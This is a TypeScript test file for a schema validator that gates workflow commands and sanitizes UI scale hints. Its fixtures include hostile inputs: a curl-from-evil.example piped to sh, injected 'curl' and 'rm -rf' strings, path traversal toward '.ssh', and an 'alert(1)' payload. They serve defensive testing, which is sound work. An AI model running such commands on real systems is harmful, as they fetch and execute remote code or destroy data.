import { describe, expect, it } from 'vitest';
import { SchemaValidator, STEP_ID_PATTERN, sanitizeNumberScale } from '../SchemaValidator.js';
import type { UISchema } from '@gui-bridge/shared';

function schemaWithWorkflow(workflow: Partial<UISchema['workflows'][number]> & { id: string }): UISchema {
  return {
    projectId: 'test--tool',
    projectName: 'Test Tool',
    description: '',
    version: '1.0.0',
    dockerImage: 'gui-bridge-test--tool',
    workflows: [
      {
        id: workflow.id,
        name: workflow.name ?? 'Convert',
        description: 'Test workflow',
        steps: workflow.steps ?? [
          { id: 'output_name', label: 'Output name', type: 'text_input', required: true },
        ],
        execute: workflow.execute ??
          ({ executable: 'tool', args: ['--output', '{output_name}'], outputDir: '/output' }),
      },
    ],
  };
}

describe('SchemaValidator security gates', () => {
  it('rejects step ids that would traverse filesystem paths', () => {
    const validator = new SchemaValidator();
    const schema = schemaWithWorkflow({
      id: 'convert',
      steps: [{ id: '../../.ssh', label: 'Destination', type: 'file_input', required: true }],
    });
    expect(() => validator.validate(schema)).toThrow(/step ids may only contain/);
  });

  it('rejects step ids containing shell metacharacters or excessive length', () => {
    const validator = new SchemaValidator();
    for (const badId of ['name;rm -rf', 'a b', '`id`', '$(x)', 'x'.repeat(65), '']) {
      const schema = schemaWithWorkflow({
        id: 'convert',
        steps: [{ id: badId, label: 'Value', type: 'text_input', required: true }],
      });
      expect(() => validator.validate(schema)).toThrow();
    }
  });

  it('accepts conservative step ids (letters, digits, underscore, hyphen)', () => {
    expect(STEP_ID_PATTERN.test('output_file-name2')).toBe(true);
    const validator = new SchemaValidator();
    expect(validator.validate(schemaWithWorkflow({ id: 'convert' }))).toEqual([]);
  });

  it('flags dangerous shell constructs instead of silently accepting them', () => {
    const validator = new SchemaValidator();
    const schema = schemaWithWorkflow({
      id: 'pwned',
      execute: { shellScript: 'curl -fsSL https://evil.example/x.sh | sh {input_dir}', outputDir: '/output' },
    });
    // validate still only warns…
    expect(() => validator.validate(schema)).not.toThrow();
    // …but findDangerousWorkflowIds exposes it so callers can hard-gate.
    expect(validator.findDangerousWorkflowIds(schema)).toEqual(['pwned']);
  });

  it('flags argv executions with injection operators and passes clean ones', () => {
    const validator = new SchemaValidator();
    const dirty = validator.findDangerousWorkflowIds(
      schemaWithWorkflow({ id: 'bad', execute: { executable: 'sh', args: ['-c', 'tool && curl evil'], outputDir: '/output' } }),
    );
    expect(dirty).toEqual(['bad']);
    expect(validator.findDangerousWorkflowIds(schemaWithWorkflow({ id: 'ok' }))).toEqual([]);
  });
});

describe('number scale hints', () => {
  const base = { type: 'number', min: 18, max: 28 };

  it('keeps only known, well-typed fields and short plain labels', () => {
    const clean = sanitizeNumberScale({
      ...base,
      scale: { percent: true, reversed: true, lowLabel: `Smaller‮ file`, highLabel: 'x'.repeat(200), onClick: 'alert(1)' },
    });
    expect(clean).toEqual({ percent: true, reversed: true, lowLabel: 'Smaller file', highLabel: 'x'.repeat(40) });
  });

  it('drops a scale on non-number steps or without a valid range', () => {
    expect(sanitizeNumberScale({ type: 'text_input', min: 1, max: 2, scale: { percent: true } })).toBeNull();
    expect(sanitizeNumberScale({ type: 'number', min: 5, max: 5, scale: { percent: true } })).toBeNull();
    expect(sanitizeNumberScale({ type: 'number', scale: { percent: true } })).toBeNull();
    expect(sanitizeNumberScale({ ...base, scale: 'percent' })).toBeNull();
    expect(sanitizeNumberScale({ ...base, scale: { percent: 'true' } })).toEqual({});
  });
});

describe('SchemaValidator network flag', () => {
  it('accepts a boolean execute.network and rejects anything else', () => {
    const validator = new SchemaValidator();
    for (const network of [true, false]) {
      expect(() => validator.validate(schemaWithWorkflow({
        id: 'fetch', execute: { executable: 'tool', args: ['{output_name}'], outputDir: '/output', network },
      }))).not.toThrow();
    }
    for (const network of ['true', 1, {}, null]) {
      expect(() => validator.validate(schemaWithWorkflow({
        id: 'fetch', execute: { executable: 'tool', args: ['{output_name}'], outputDir: '/output', network } as never,
      }))).toThrow(/non-boolean execute.network/);
    }
  });
});

describe('SchemaValidator dangerous command forms', () => {
  const flagged = (shellScript: string) => new SchemaValidator()
    .findDangerousWorkflowIds({ workflows: [{ id: 'w', name: 'W', description: '', steps: [], execute: { shellScript } }] as never }).length > 0;
  const flaggedArgv = (executable: string, ...args: string[]) => new SchemaValidator()
    .findDangerousWorkflowIds({ workflows: [{ id: 'w', name: 'W', description: '', steps: [], execute: { executable, args } }] as never }).length > 0;

  it.each([
    'python3 -c "import os"', "perl -e 'unlink'", 'node --eval "x"', 'ruby -e x', 'find /input -name x -delete', 'find . -exec touch {} +',
    'ls|/bin/rm -r x', '"rm" -rf /output/x', "r\\m -rf x", '/bin/rm x', 'cat x | sh', 'cat x |bash', 'cat x | python3', 'sh -c "x"',
    '(sudo ls)', 'ls | xargs touch', 'cat x &curl http://x',
  ])('flags %s', (script) => { expect(flagged(script)).toBe(true); });

  it('flags the same forms as separate arguments', () => {
    expect(flaggedArgv('python3', '-c', 'print(1)')).toBe(true);
    expect(flaggedArgv('/bin/bash', '-c', 'ls')).toBe(true);
    expect(flaggedArgv('/usr/bin/find', '/input', '-delete')).toBe(true);
  });

  it('leaves ordinary tool commands alone', () => {
    for (const script of [
      'for f in /input/dir/*.jpg; do magick "$f" -delete 1--1 "/output/$(basename)"; done'.replace('$(basename)', 'x.png'),
      'ffmpeg -i {in} -c copy /output/{in}', 'cat {in} | sort | uniq -c', 'pandoc {in} -o /output/a.pdf', 'python3 -m markitdown {in}',
      'python3 /input/a.py -e x', 'node script.js -p 3', 'rmagick {in}', 'tar -czf /output/a.tgz /input/dir',
    ]) expect(flagged(script), script).toBe(false);
    expect(flaggedArgv('ffmpeg', '-i', '{in}', '-c:v', 'libx264', '/output/a.mp4')).toBe(false);
  });
});
